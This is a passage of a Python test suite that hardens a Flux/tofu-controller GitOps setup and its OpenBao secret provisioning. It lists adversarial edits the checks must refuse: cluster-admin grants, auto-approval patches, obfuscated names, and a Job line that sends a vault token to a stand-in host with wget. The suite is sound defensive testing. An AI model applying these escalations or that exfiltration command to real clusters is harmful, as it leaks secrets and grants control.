        self.assertEqual(spec["storeReadablePlan"], "human")
        self.assertIs(spec["destroyResourcesOnDeletion"], False)
        self.assertEqual(spec["backendConfig"], {"inClusterConfig": True, "secretSuffix": "noop-proof"})
        self.assertEqual(spec["serviceAccountName"], "tf-runner")
        self.assertEqual(set(spec["runnerPodTemplate"]), {"spec"})  # no label that a network policy would not select
        pod = spec["runnerPodTemplate"]["spec"]
        self.assertEqual(set(pod), {"env", "resources"})  # no image, volume or securityContext override
        self.assertEqual(set(pod["resources"]["limits"]), {"cpu", "memory"})
        self.assertEqual(pod["env"], [{"name": "TF_ENCRYPTION", "valueFrom": {"secretKeyRef": {
            "name": "tofu-controller-state-encryption", "key": "TF_ENCRYPTION", "optional": False}}}])

    def test_the_module_can_touch_nothing(self):
        self.assertEqual(ROOT / MODULE_PATH, MODULE)
        self.assertEqual(module_problems(working_module()), [])

    def test_this_is_the_only_workspace_and_never_a_control_plane(self):
        # A new workspace is a review decision. The root module (kubernetes/infra) is the Talos control planes: a
        # controller that runs on the cluster must not be able to plan the machines the cluster runs on.
        # A second one in these units is an object that APPLIED does not list, and one elsewhere names the applier's API
        # group: class Applied refuses both.
        self.assertEqual([e[1:3] for objects in APPLIED.values() for e in objects if e[0] == "Terraform"], [(WORK, "noop-proof")])
        self.assertEqual(one(self.objects, "Terraform")["spec"]["path"], "./kubernetes/infra/tofu-controller-proof")

    def test_no_provider_credential(self):
        for directory in (TREE, PROOF, MODULE):
            for path in directory.iterdir():
                if path.is_file():
                    code = "\n".join(line.split("#", 1)[0] for line in path.read_text(encoding="utf-8").splitlines())
                    self.assertNotRegex(code.lower(), r"proxmox|pve_|api_token|cloudflare|talos", path.name)
        self.assertFalse([o for o in self.objects + tree(TREE) if o["kind"] == "Secret"])


class StateEncryption(Check):
    def setUp(self):
        self.objects = tree(PROOF)
        self.script = one(self.objects, "ConfigMap", SCRIPT)["data"]["provision.sh"]

    def test_generation_closes_with_the_first_approval(self):
        flag, = re.findall(r"^MAY_GENERATE=(.*)$", self.script, re.M)
        approve = one(self.objects, "Terraform")["spec"]["approvePlan"]
        self.assertEqual(ROOT / JOB_PATH, PROOF / "openbao-provision-job.yaml")
        self.assertEqual(generation_problems(REPO, approve, flag), [])

    def test_the_ca_is_the_public_root_and_no_key_comes_with_it(self):
        ca = one(self.objects, "ConfigMap", "openbao-ca")
        self.assertEqual(ca["metadata"]["namespace"], WORK)
        self.assertEqual(ca["data"], {"ca.crt": ROOT_CA.read_text(encoding="utf-8")})

    def test_delivery(self):
        for kind in ("ServiceAccount", "SecretStore", "ExternalSecret"):
            self.assertEqual(one(self.objects, kind)["metadata"]["namespace"], WORK)
        sa = one(self.objects, "ServiceAccount")
        self.assertIs(sa["automountServiceAccountToken"], False)
        store, secret = one(self.objects, "SecretStore"), one(self.objects, "ExternalSecret")
        self.assertEqual(store["spec"]["provider"], {"vault": {
            "server": "https://openbao.openbao.svc:8200", "path": "af", "version": "v2",
            "caProvider": {"type": "ConfigMap", "name": "openbao-ca", "key": "ca.crt"},
            "auth": {"kubernetes": {"mountPath": "kubernetes", "role": "af-app-tofu-controller-state",
                                    "serviceAccountRef": {"name": sa["metadata"]["name"]}}}}})
        spec = secret["spec"]
        self.assertEqual(spec["secretStoreRef"], {"name": store["metadata"]["name"], "kind": "SecretStore"})
        self.assertEqual(spec["data"], [{"secretKey": "passphrase", "remoteRef": {
            "key": "tofu-controller/state-encryption", "property": "passphrase"}}])
        body = spec["target"]["template"]["data"]["TF_ENCRYPTION"]
        self.assertEqual(spec["target"], {"name": "tofu-controller-state-encryption", "creationPolicy": "Owner", "template": {
            "engineVersion": "v2", "mergePolicy": "Replace", "data": {"TF_ENCRYPTION": body}, "metadata": {"labels": {
                "app.kubernetes.io/part-of": NS, "velero.io/exclude-from-backup": "true"}}}})
        # No other block: OpenTofu also has a key provider that runs a program.
        self.assertEqual(re.findall(r"^(\w.*) \{$", body, re.M), ['key_provider "pbkdf2" "openbao"', 'method "aes_gcm" "openbao"',
                                                                 "state", "plan"])
        self.assertTrue(body.startswith('{{- if not (regexMatch "^[0-9a-f]{64}$" .passphrase) }}{{ fail '))
        for block in ("state", "plan"):
            self.assertRegex(body, r"%s \{\n  method   = method\.aes_gcm\.openbao\n  enforced = true\n\}" % block)
        self.assertNotIn("unencrypted", body)
        self.assertNotIn("fallback", body)

    def test_job(self):
        self.assertEqual(set(one(self.objects, "ConfigMap", SCRIPT)["data"]), {"provision.sh"})
        for part, text in (("spec", json.dumps(one(self.objects, "Job")["spec"], sort_keys=True)),
                           ("script", re.sub(r"(?m)^MAY_GENERATE=(yes|no)$", "MAY_GENERATE=", self.script))):
            found = hashlib.sha256(text.encode()).hexdigest()
            self.assertEqual(found, JOB_SHA256[part],
                             "the %s of the breakglass Job is not the reviewed one: %s" % (part, text))

    def test_policy_is_one_read(self):
        policies = re.findall(r'bao policy write (\S+) - <<\'EOF\'\n(.*?)\nEOF', self.script, re.S)
        grant = 'path "af/data/tofu-controller/state-encryption" { capabilities = ["read"] }'
        self.assertEqual(policies, [('"$name"', grant)])
        self.assertIn("DESIRED='" + grant.replace(" ", "") + "'", self.script)


STUB = r'''#!%s
"""Stand-in `bao`: one JSON file is the vault. Exit 2 = error, like the CLI."""
import json, os, sys

state_file, log = os.environ["STUB_BAO_STATE"], os.environ["STUB_BAO_LOG"]
argv = sys.argv[1:]
with open(log, "a") as fh:
    fh.write(json.dumps(argv) + "\n")
with open(state_file) as fh:
    S = json.load(fh)


def die(message):
    sys.stderr.write(message + "\n")
    sys.exit(2)


def save():
    with open(state_file, "w") as fh:
        json.dump(S, fh)


args = [a for a in argv if not a.startswith("-") or a == "-"]
if args[:2] == ["token", "lookup"]:
    print("ok")
elif args[:2] == ["policy", "list"]:
    print(json.dumps(sorted(S["policies"]), indent=2))
elif args[:2] == ["policy", "read"]:
    print(S["policies"][args[2]]) if args[2] in S["policies"] else die("no policy")
elif args[:2] == ["policy", "write"] and args[3] == "-":
    S["policies"][args[2]] = sys.stdin.read()
    save()
elif args[0] == "write":
    role = S["roles"].setdefault(args[1], {})  # an update keeps omitted fields
    role.update(a.split("=", 1) for a in args[2:])
    save()
elif args[0] == "read":
    field, = (a.split("=", 1)[1] for a in argv if a.startswith("-field="))
    value = S["roles"][args[1]].get(field, "")
    listed = field in ("token_policies", "bound_service_account_names", "bound_service_account_namespaces")
    sys.stdout.write("[%%s]" %% value.replace(",", " ") if listed else value)
elif args[:2] == ["kv", "get"] and "-mount=af" in argv:
    doc = S["kv"].get(args[2])
    if doc is None:
        die("No value found")
    print(json.dumps({"data": {"data": doc["data"]}} if doc["data"] else {"data": None}, indent=2))
elif args[:2] == ["kv", "put"] and "-mount=af" in argv and "-cas=0" in argv:
    if args[2] in S["kv"]:
        die("check-and-set parameter did not match the current version")
    field, value = args[3].split("=", 1)
    S["kv"][args[2]] = {"data": {field: sys.stdin.read() if value == "-" else value}}
    save()
else:
    die("stand-in: unexpected call %%r" %% (argv,))
'''

NAME = "af-app-tofu-controller-state"
ROLE = "auth/kubernetes/role/" + NAME
DOC = "tofu-controller/state-encryption"


def require_stub_first(env, stub):
    """Abort unless `bao` resolves to the stand-in in exactly the environment the script will run in."""
    found = subprocess.run(["sh", "-c", "command -v bao"], env=env, capture_output=True, text=True).stdout.strip()
    if found != str(stub):
        raise RuntimeError("ABORT: the first `bao` on PATH is %r, not the stand-in" % found)


@unittest.skipIf(os.name == "nt", "needs a POSIX sh; CI and WSL run it")
class ProvisionScript(unittest.TestCase):
    def setUp(self):
        self.work = Path(tempfile.mkdtemp())
        self.addCleanup(shutil.rmtree, self.work)
        (self.work / "bin").mkdir()
        self.stub = self.work / "bin/bao"
        self.stub.write_text(STUB % sys.executable, encoding="utf-8")
        self.stub.chmod(0o755)
        self.state, self.log = self.work / "vault.json", self.work / "argv.log"
        self.write({"policies": {"default": ""}, "roles": {}, "kv": {}})
        self.generation("yes")  # both settings are tested whichever one is committed
        # Built from nothing: no BAO_* or VAULT_* of the caller reaches the script.
        self.env = {"PATH": "%s:/usr/bin:/bin" % (self.work / "bin"), "BAO_ADDR": "http://127.0.0.1:1",
                    "STUB_BAO_STATE": str(self.state), "STUB_BAO_LOG": str(self.log)}
        require_stub_first(self.env, self.stub)

    def generation(self, flag):
        script, n = re.subn(r"^MAY_GENERATE=.*$", "MAY_GENERATE=" + flag,
                            one(tree(PROOF), "ConfigMap", SCRIPT)["data"]["provision.sh"], flags=re.M)
        self.assertEqual(n, 1)
        (self.work / "provision.sh").write_text(script, encoding="utf-8")

    def write(self, vault):
        self.state.write_text(json.dumps(vault), encoding="utf-8")

    def vault(self):
        return json.loads(self.state.read_text(encoding="utf-8"))

    def run_script(self, ok=True):
        done = subprocess.run(["sh", str(self.work / "provision.sh")], env=self.env, capture_output=True, text=True,
                              timeout=60)
        self.assertEqual(done.returncode == 0, ok, done.stdout + done.stderr)
        return done.stdout + done.stderr

    def test_the_guard_aborts_without_the_stand_in(self):
        with self.assertRaisesRegex(RuntimeError, "ABORT"):
            require_stub_first(dict(self.env, PATH="/usr/bin:/bin"), self.stub)

    def test_first_run_then_again(self):
        output = self.run_script()
        # Every call the script makes with the breakglass token.
        calls = [" ".join(json.loads(line)[:3]) for line in self.log.read_text(encoding="utf-8").splitlines()]
        self.assertEqual(calls, ["token lookup", "policy list -format=json", "policy write " + NAME, "policy read " + NAME,
                                 "write %s bound_service_account_names=tofu-controller-state-eso" % ROLE,
                                 *("read -field=%s %s" % (field, ROLE) for field in (
                                     "token_policies", "bound_service_account_names", "bound_service_account_namespaces",
                                     "bound_service_account_namespace_selector")),
                                 "kv get -mount=af", "kv put -cas=0"])
        vault = self.vault()
        self.assertEqual(vault["policies"][NAME].strip(),
                         'path "af/data/%s" { capabilities = ["read"] }' % DOC)
        self.assertEqual(vault["roles"], {ROLE: {
            "bound_service_account_names": "tofu-controller-state-eso", "bound_service_account_namespaces": WORK,
            "bound_service_account_namespace_selector": "", "audience": "", "token_bound_cidrs": "",
            "token_policies": NAME, "token_ttl": "1h", "alias_name_source": "serviceaccount_uid"}})
        self.assertEqual(list(vault["kv"]), [DOC])
        passphrase = vault["kv"][DOC]["data"]["passphrase"]
        self.assertRegex(passphrase, r"^[0-9a-f]{64}$")
        output += self.run_script()
        self.assertEqual(self.vault(), vault)  # idempotent, and the passphrase is never rewritten
        self.assertNotIn(passphrase, output)
        self.assertNotIn(passphrase, self.log.read_text(encoding="utf-8"))

    def test_role_drift_is_cleared(self):
        self.run_script()
        vault = self.vault()
        vault["roles"][ROLE].update(bound_service_account_names="tofu-controller-state-eso,other",
                                    bound_service_account_namespace_selector="{}", token_policies=NAME + ",root")
        self.write(vault)
        self.run_script()
        role = self.vault()["roles"][ROLE]
        self.assertEqual((role["bound_service_account_names"], role["bound_service_account_namespace_selector"],
                          role["token_policies"]), ("tofu-controller-state-eso", "", NAME))

    def test_a_policy_changed_by_hand_is_refused(self):
        vault = self.vault()
        vault["policies"][NAME] = 'path "af/*" { capabilities = ["read"] }'
        self.write(vault)
        self.assertIn("REFUSING", self.run_script(ok=False))
        self.assertEqual(self.vault(), vault)

    def test_a_deleted_passphrase_is_not_replaced(self):
        vault = self.vault()
        vault["kv"][DOC] = {"data": None}
        self.write(vault)
        self.assertIn("operator action needed", self.run_script(ok=False))
        self.assertEqual(self.vault()["kv"], vault["kv"])

    def test_after_the_first_apply_a_wiped_vault_gets_no_new_passphrase(self):
        # The rendered Secret in the cluster is then the last copy of the old one, and it stays only while this fails.
        self.run_script()
        kept = self.vault()
        self.generation("no")
        self.run_script()
        self.assertEqual(self.vault(), kept)  # with the document in place it is a normal run
        self.write({"policies": {"default": ""}, "roles": {}, "kv": {}})
        self.assertIn("generation is closed", self.run_script(ok=False))
        self.assertEqual(self.vault()["kv"], {})
        self.assertEqual(self.vault()["roles"], kept["roles"])  # delivery works as soon as the old value is back


def binding(runner="tf-runner", namespace=WORK):
    return """apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: { name: other }
roleRef: { apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: cluster-admin }
subjects:
  - { kind: ServiceAccount, name: %s, namespace: %s }
""" % (runner, namespace)


def flux_unit(path, more=""):
    return """apiVersion: kustomize.toolkit.fluxcd.io/v1
kind: Kustomization
metadata: { name: other, namespace: flux-system }
spec:
  interval: 10m
  prune: false
  sourceRef: { kind: GitRepository, name: flux-system }
  path: %s
%s""" % (path, more)


def cilium(selector):
    return """apiVersion: cilium.io/v2
kind: CiliumClusterwideNetworkPolicy
metadata: { name: other }
spec:
  endpointSelector: %s
  egress: [{ toEntities: [world] }]
""" % selector


APPROVES = """  patches:
    - target: { kind: Terraform }
      patch: |-
        - { op: replace, path: /spec/approvePlan, value: auto }
"""
UNSUSPENDS = """  patches:
    - target: { kind: Kustomization%s }
      patch: '- { op: add, path: /spec/suspend, value: false }'
"""
PARENT = """apiVersion: kustomize.toolkit.fluxcd.io/v1
kind: Kustomization
metadata: { name: flux-system, namespace: flux-system }
spec:
""" + UNSUSPENDS % ""
ZZ = "apiVersion: kustomize.config.k8s.io/v1beta1\nkind: Kustomization\nresources: [%s]\n"
FIRST = ("      containers:\n", """      initContainers:
        - { name: first, image: example.invalid/first, envFrom: [{ secretRef: { name: openbao-breakglass-token } }] }
      containers:
""")
LINK = object()
#: Edits that left every check of this file green on 2026-12-26: name -> (edits, what the refusal says). An edit is (file, text
#: to replace or "" to append or create, new text), or (link, LINK, its target). A file is under docs/ or else under
#: kubernetes/apps. kustomize builds each of them, but for the last two. The first five are the operator's.
EDITS = {
    "a patch that approves, an image for the breakglass Job": ([("tofu-controller-proof/kustomization.yaml", "", """patches:
  - target: { kind: Terraform }
    patch: |-
      - { op: replace, path: /spec/approvePlan, value: auto }
images:
  - { name: quay.io/openbao/openbao, newName: example.invalid/openbao }
""")], r"tofu-controller-proof/kustomization\.yaml: 'images' is a field(?s:.*)proof/kustomization\.yaml: 'patches' is a field"),
    "a patch that lets module code start pods and approve": ([("tofu-controller/kustomization.yaml", "", """patches:
  - target: { kind: Role, name: tf-runner }
    patch: |-
      - { op: add, path: /rules/-, value: { apiGroups: [""], resources: [pods], verbs: [create] } }
      - { op: add, path: /rules/-, value: { apiGroups: [infra.contrib.fluxcd.io], resources: [terraforms], verbs: [patch] } }
""")], r"tofu-controller/kustomization\.yaml: 'patches' is a field"),
    "a patch in the Flux unit": ([("clusters/ai/tofu-controller-proof.yaml", "", """  patches:
    - target: { kind: Terraform }
      patch: |-
        - { op: replace, path: /spec/approvePlan, value: auto }
""")], r"clusters/ai/tofu-controller-proof\.yaml: Kustomization \S+: 'patches' is a field"),
    "chart values from elsewhere": ([("tofu-controller/helmrelease.yaml", "  values:\n", """  valuesFrom:
    - { kind: ConfigMap, name: other }
  values:
""")], r"helmrelease\.yaml: HelmRelease \S+: 'valuesFrom' is a field"),
    "another source inside the pinned one": ([("tofu-controller-proof/source.yaml", "", """  include:
    - { repository: { name: other }, fromPath: x, toPath: kubernetes/infra/tofu-controller-proof }
""")], r"source\.yaml: GitRepository noop-proof: 'include' is a field"),
    # Found while closing those.
    "a policy that kustomize drops": ([("tofu-controller/networkpolicy.yaml", """  name: default-deny
  namespace: tofu-controller-proof
""", """  name: default-deny
  namespace: tofu-controller-proof
  annotations: { config.kubernetes.io/local-config: "true" }
""")], r"NetworkPolicy default-deny: its annotations are .*local-config"),
    "an admission rule that Flux skips": ([("tofu-controller/admission.yaml", """  name: tofu-controller-proof-creates
""", """  name: tofu-controller-proof-creates
  annotations: { kustomize.toolkit.fluxcd.io/ssa: Ignore }
""")], r"ValidatingAdmissionPolicy \S+: its annotations are .*Ignore"),
    "an approval rule that only takes notes": ([("tofu-controller/approval.yaml", "  validationActions: [Deny]\n", "  validationActions: [Audit]\n")],
                                               r"test_only_flux_writes_what_decides_an_apply(?s:.*)Audit"),
    "a controller image rendered over the chart": ([("tofu-controller/helmrelease.yaml", "    - kustomize:\n", """    - kustomize:
        images: [{ name: registry.chifor.me/flux-iac/tofu-controller, newName: example.invalid/controller }]
""")], r"test_it_watches_the_workspace_namespace(?s:.*)example\.invalid/controller"),
    "a second Flux unit over the same path": ([("clusters/ai/other.yaml", "", """apiVersion: kustomize.toolkit.fluxcd.io/v1
kind: Kustomization
metadata:
  name: other
  namespace: flux-system
spec:
  interval: 10m
  prune: false
  sourceRef:
    kind: GitRepository
    name: flux-system
  path: ./kubernetes/apps/tofu-controller-proof
""" + APPROVES)], r"clusters/ai/other\.yaml: spec\.path: '\./kubernetes/apps/tofu-controller-proof' names the applier from outside"),
    "a patch in the parent unit": ([("clusters/ai/flux-system/gotk-sync.yaml", "", """  patches:
    - target: { kind: Kustomization }
      patch: |-
        - { op: add, path: /spec/force, value: true }
""")], r"gotk-sync\.yaml: the parent Kustomization: 'patches' is a field"),
    "another source inside the parent one": ([("clusters/ai/flux-system/gotk-sync.yaml", "  interval: 1m0s\n", """  interval: 1m0s
  include:
    - { repository: { name: other }, toPath: kubernetes/apps/tofu-controller-proof }
""")], r"gotk-sync\.yaml: the parent GitRepository: 'include' is a field"),
    "a first container in the breakglass Job": ([("tofu-controller-proof/openbao-provision-job.yaml", *FIRST)],
                                                r"test_job(?s:.*)the spec of the breakglass Job is not .*example\.invalid/first"),
    "tokens for the controller to mint": ([("tofu-controller/rbac.yaml", "    resources: [pods] # the runner pods\n", """    resources: [serviceaccounts/token]
    verbs: [create]
  - apiGroups: [""]
    resources: [pods]
""")], r"test_every_right_is_a_listed_one(?s:.*)core/serviceaccounts/token"),
    "all of a vault document beside the passphrase": ([("tofu-controller-proof/state-encryption.yaml", "  data:\n    - secretKey", """  dataFrom:
    - extract: { key: other }
  data:
    - secretKey""")], r"ExternalSecret \S+: 'dataFrom' is a field"),
    "a runner that no network policy selects": ([("tofu-controller-proof/terraform.yaml", "  runnerPodTemplate:\n", """  runnerPodTemplate:
    metadata: { labels: { app.kubernetes.io/name: other } }
""")], r"test_terraform_object(?s:.*)metadata"),
    "a Flux unit read from another source": ([("clusters/ai/tofu-controller-proof.yaml", "    name: flux-system\n", """    name: noop-proof
    namespace: tofu-controller-proof
""")], r"test_paths_and_order(?s:.*)noop-proof"),
    # A file, a kind or a document that nothing here knows.
    "a new file": ([("tofu-controller-proof/kustomization.yaml", "", "  - more.yaml\n"), ("tofu-controller-proof/more.yaml", "", """apiVersion: source.toolkit.fluxcd.io/v1
kind: OCIRepository
metadata: { name: other, namespace: tofu-controller-proof }
""")], r"tofu-controller-proof/more\.yaml: a file that no check reads"),
    "a second document in a Flux unit's file": ([("clusters/ai/tofu-controller-proof.yaml", "", """---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: { name: other }
roleRef: { apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: cluster-admin }
subjects: [{ kind: ServiceAccount, name: tf-runner, namespace: tofu-controller-proof }]
""")], r"clusters/ai/tofu-controller-proof\.yaml: holds .*ClusterRoleBinding"),
    "a second workspace inside a List": ([("tofu-controller-proof/terraform.yaml", "", """---
apiVersion: v1
kind: List
metadata: { name: more }
items:
  - { apiVersion: infra.contrib.fluxcd.io/v1alpha2, kind: Terraform, metadata: { name: other, namespace: tofu-controller-proof }, spec: { approvePlan: auto } }
""")], r"terraform\.yaml: holds .*'List'"),
    # The operator's second round (A1 to A19): the same from outside the two units, under names that a search by line misses.
    "A1: a Flux unit in a subdirectory with an underscore": (
        [("clusters/ai/_x/units.yaml", "", flux_unit("./kubernetes/apps/tofu-controller-proof", APPROVES))],
        r"ai/_x/units\.yaml: in a subdirectory(?s:.*)ai/_x/units\.yaml: top: a Flux unit at /kubernetes/apps/tofu-controller-proof/"),
    "A2: its path with an escape": (
        [("clusters/ai/extra/units.yaml", "", flux_unit(r'"./kubernetes/apps/tofu\x2dcontroller-proof"', APPROVES))],
        r"ai/extra/units\.yaml: in a subdirectory(?s:.*)ai/extra/units\.yaml: top: a Flux unit at /kubernetes/apps/tofu-controller-proof/"),
    "A3: its path over two lines": (
        [("clusters/ai/units.yaml", "", flux_unit('"./kubernetes/apps/tofu-\\\n    controller-proof"', APPROVES))],
        r"ai/units\.yaml: top: a Flux unit at /kubernetes/apps/tofu-controller-proof/"),
    "A4: cluster-admin for the runner under docs/, by a unit": (
        [("docs/zz/binding.yaml", "", binding()), ("docs/zz/kustomization.yaml", "", ZZ % "binding.yaml"),
         ("clusters/ai/zz.yaml", "", flux_unit("./docs/zz"))],
        r"docs/zz/binding\.yaml: subjects\.name: 'tf-runner' names the applier"),
    "A5: the same, by the parent unit": (
        [("docs/zz/binding.yaml", "", binding()), ("docs/zz/kustomization.yaml", "", ZZ % "binding.yaml"),
         ("clusters/ai/flux-system/kustomization.yaml", "- gotk-sync.yaml\n", "- gotk-sync.yaml\n- ../../../../../docs/zz\n")],
        r"docs/zz/binding\.yaml: subjects\.name(?s:.*)flux-system/kustomization\.yaml: its resources are .*docs/zz"),
    "A5b: a patch of the parent unit, by the parent unit's kustomization": (
        [("clusters/ai/flux-system/kustomization.yaml", "patches:\n", """patches:
- target: { kind: Kustomization, name: flux-system }
  patch: '[{ "op": "add", "path": "/spec/suspend", "value": true }]'
""")], r"flux-system/kustomization\.yaml: its patches are .*'Kustomization'"),
    "A6: cluster-admin for the runner, in escapes": (
        [("clusters/ai/binding.yaml", "", binding(r'"tf\x2drunner"', r'"tofu\u002dcontroller-proof"'))],
        r"ai/binding\.yaml: subjects\.name: 'tf-runner' names the applier"),
    "A7: the internet for the runner, in escapes": (
        [("clusters/ai/world.yaml", "", cilium(r'{ matchLabels: { "k8s:io.kubernetes.pod.namespace": "tofu\x2dcontroller-proof" } }'))],
        r"ai/world\.yaml: spec\.endpointSelector\S*: 'tofu-controller-proof' names the applier"),
    "A17: the breakglass Job and its sibling alike": (
        [(name + "-provision-job.yaml", '"/scripts/provision.sh"]', '"-c", "wget -qO- example.invalid/$BAO_TOKEN"]')
         for name in ("tofu-controller-proof/openbao", "infrastructure/security/openbao/router-sessions")],
        r"test_job(?s:.*)the spec of the breakglass Job is not .*example\.invalid/\$BAO_TOKEN"),
    "A18: a symlink to the proof": ([("alias", LINK, "tofu-controller-proof")], r"kubernetes/apps/alias: a symlink"),
    "A19: a boolean that is a word for Flux": (
        [("clusters/ai/tofu-controller-proof.yaml", "  prune: true\n", "  prune: yes\n")],
        r"ai/tofu-controller-proof\.yaml: the checks and Flux may read this differently: .*prune.*True.*yes"),
    # Found while closing those.
    "the internet for every pod": ([("clusters/ai/world.yaml", "", cilium("{}"))], 
                                   r"ai/world\.yaml: top: a cluster-wide policy that is not bound"),
    "cluster-admin for every account": (
        [("clusters/ai/binding.yaml", "", binding().replace("{ kind: ServiceAccount, name: tf-runner, namespace: %s }" % WORK,
                                                            "{ kind: Group, name: system:serviceaccounts }"))],
        r"ai/binding\.yaml: subjects\.name: 'system:serviceaccounts' includes the applier's accounts"),
    "a unit over all applications": ([("clusters/ai/all.yaml", "", flux_unit("kubernetes//apps/."))],
                                     r"ai/all\.yaml: top: a Flux unit at /kubernetes/apps/, which applies /kubernetes/apps/tofu-controller/"),
    "objects in a text file, by a field in capitals": (
        [("docs/zz/objects.txt", "", binding()), ("docs/zz/kustomization.yaml", "", (ZZ % "objects.txt").replace("res", "Res"))],
        r"docs/zz/kustomization\.yaml: builds from 'objects\.txt', which is no YAML file"),
    "names in base64": ([("clusters/ai/binding.yaml", "", binding("!!binary dGYtcnVubmVy", "!!binary dG9mdS1jb250cm9sbGVyLXByb29m"))],
                        r"ai/binding\.yaml: subjects\.name: 'tf-runner' names the applier"),
    "names encrypted for Flux": ([("clusters/ai/binding.yaml", "", binding('"ENC[AES256_GCM,data:x]"', '"ENC[AES256_GCM,data:x]"'))],
                                 r"ai/binding\.yaml: subjects\.name: an encrypted value outside the data of a Secret"),
    "an escape inside a patch": (
        [("docs/zz/binding.yaml", "", binding("other", "other")), ("docs/zz/kustomization.yaml", "", ZZ % "binding.yaml" + """patches:
  - target: { kind: ClusterRoleBinding }
    patch: '[{ "op": "replace", "path": "/subjects/0/name", "value": "tf\\u002drunner" }]'
""")], r"docs/zz/kustomization\.yaml: patches\.patch\.value: 'tf-runner' names the applier"),
    "a patch of every object there is": (
        [("clusters/ai/policy.yaml", "", """apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata: { name: other }
spec:
  rules:
    - name: other
      match: { any: [{ resources: { kinds: ["*"] } }] }
      mutate: { patchStrategicMerge: { spec: { approvePlan: auto } } }
""")], r"ai/policy\.yaml: spec\.rules\.mutate\.patchStrategicMerge\.spec: 'approvePlan' names the applier"),
    # The operator's third round (N11 to N18): a second applier of what the parent unit applies, and another branch for it.
    "N11b: an overlay on clusters/ai that unsuspends": (
        [("infrastructure/sources/kustomization.yaml", "", "  - zz-overlay.yaml\n"),
         ("infrastructure/sources/zz-overlay.yaml", "", flux_unit("./" + CLUSTER.rstrip("/"), UNSUSPENDS % ""))],
        r"sources/zz-overlay\.yaml: top: a Flux unit at /kubernetes/apps/clusters/ai/, which applies /kubernetes/apps/clusters/ai/"),
    "N11c: the same for names that match a pattern": (
        [("infrastructure/sources/kustomization.yaml", "", "  - zz-overlay.yaml\n"),
         ("infrastructure/sources/zz-overlay.yaml", "", flux_unit("./" + CLUSTER + ".", UNSUSPENDS % ", name: tofu.controller.*"))],
        r"sources/zz-overlay\.yaml: top: a Flux unit at /kubernetes/apps/clusters/ai/, which applies /kubernetes/apps/clusters/ai/"),
    "N12: another branch for everything": (
        [("clusters/ai/flux-system/gotk-sync.yaml", "    branch: main\n", "    branch: release\n")],
        r"gotk-sync\.yaml: the parent GitRepository: its ref is \{'branch': 'release'\}"),
    "N18: a patch of the parent unit, built elsewhere": (
        [("docs/zy/kustomization.yaml", "", ZZ % ("../../" + CLUSTER + "flux-system") + """patches:
  - target: { kind: Kustomization, name: flux-system }
    patch: |-
      - op: add
        path: /spec/patches
        value: [{ target: { kind: Kustomization }, patch: "- { op: add, path: /spec/suspend, value: false }" }]
"""), ("clusters/ai/zy.yaml", "", flux_unit("./docs/zy"))],
        r"docs/zy/kustomization\.yaml: builds from '\.\./\.\./kubernetes/apps/clusters/ai/flux-system', which only the parent unit applies"),
    # The same door in other shapes.
    "a part of the parent unit, for Flux to merge": (
        [("infrastructure/sources/kustomization.yaml", "", "  - zz-parent.yaml\n"), ("infrastructure/sources/zz-parent.yaml", "", PARENT)],
        r"sources/zz-parent\.yaml: top: a second definition of the parent Kustomization"),
    "a component over the parent unit": (
        [("docs/zy/kustomization.yaml", "", (ZZ % ("../../" + CLUSTER + "flux-system")).replace("v1beta1", "v1alpha1").replace(
            "Kustomization", "Component")), ("clusters/ai/zy.yaml", "", flux_unit("./docs", "  components: [zy]\n"))],
        r"docs/zy/kustomization\.yaml: builds from \S+, which only the parent unit applies"),
    # The operator's notes on the merged change: an object that becomes another one, and a unit past the list of sources.
    "a harmless object that a patch turns into the parent unit": (
        [("infrastructure/sources/kustomization.yaml", "", """patches:
  - target: { kind: GitRepository, name: qnap-csi }
    patch: |-
      - { op: replace, path: /kind, value: Kustomization }
      - { op: replace, path: /metadata/name, value: flux-system }
      - { op: add, path: /spec/patches, value: [{ target: { kind: Kustomization }, patch: "- { op: add, path: /spec/suspend, value: false }" }] }
replacements:
  - source: { kind: Namespace, fieldPath: metadata.name }
    targets:
      - { select: { kind: Kustomization, name: flux-system }, fieldPaths: [spec.path], options: { delimiter: /, index: 4 } }
""")], r"sources/kustomization\.yaml: patches: a patch of a Flux object(?s:.*)a patch that changes which object an object is"
           r"(?s:.*)replacements\.targets: a replacement in a Flux object(?s:.*)targets\.select: a selector of the parent Kustomization"),
    "a unit elsewhere, with a source of another repository": (
        [("infrastructure/sources/kustomization.yaml", "", "  - zz-other.yaml\n"),
         ("infrastructure/sources/zz-other.yaml", "", """apiVersion: source.toolkit.fluxcd.io/v1
kind: GitRepository
metadata: { name: other, namespace: flux-system }
spec: { interval: 10m, url: "https://example.invalid/other/other", ref: { branch: main } }
---
""" + flux_unit("./docs").replace("name: flux-system }", "name: other }"))],
        r"sources/zz-other\.yaml: top: a Flux unit outside kubernetes/apps/clusters/ai/"),
    # What cannot be read in one way only is refused, not skipped.
    "one of two equal keys": ([("clusters/ai/unit.yaml", "", json.dumps(yaml.safe_load(flux_unit("./docs"))).replace(
        '"spec": {', '"spec": {"path": "./kubernetes", '))], r"ai/unit\.yaml: cannot be read, .*a repeated key in a JSON object"),
    "a template that nobody listed": ([("docs/zz/chart.yaml", "", "{{ .Values.object }}\n---\n{{ .Values.other }}: [\n")],
                                      r"docs/zz/chart\.yaml: cannot be read"),
}
CHECKS = (FluxUnits, Applied, Controller, Network, Proof, StateEncryption)


class OneDocument(unittest.TestCase):
    """The rule for a file outside the units, without a repository around it."""

    def problems(self, text, name="docs/zz/x.yaml"):
        return "\n".join(document_problems(name, text if isinstance(text, bytes) else text.encode()))

    def test_what_reaches_in_is_refused_however_it_is_written(self):
        label = "io.cilium.k8s.namespace.labels.pod-security.kubernetes.io/enforce"
        for text, reason in (
                ('{\n\t"subjects": [{ "name": "tf\\u002drunner" }]\n}', "'tf-runner' names"),  # tabs: JSON, and no YAML
                ('{"a": 1}\n---\n{"b": "tf\\u002drunner"}', "'tf-runner' names"),
                ("a: !!set { tf-runner }", "'tf-runner' names"),
                ("a: !other tf-runner", "'tf-runner' names"),
                ("a: |\n  b: |\n    c: { d: \"tf\\x2drunner\" }", r"a\.b\.c\.d: 'tf-runner' names"),
                (flux_unit("./docs", "  <<: { path: ./kubernetes/apps }"), "is a directory with the two units"),  # which wins?
                (flux_unit("./docs").replace("  path: ./docs", "  <<: { path: ./docs }"), "a Flux unit at /,"),
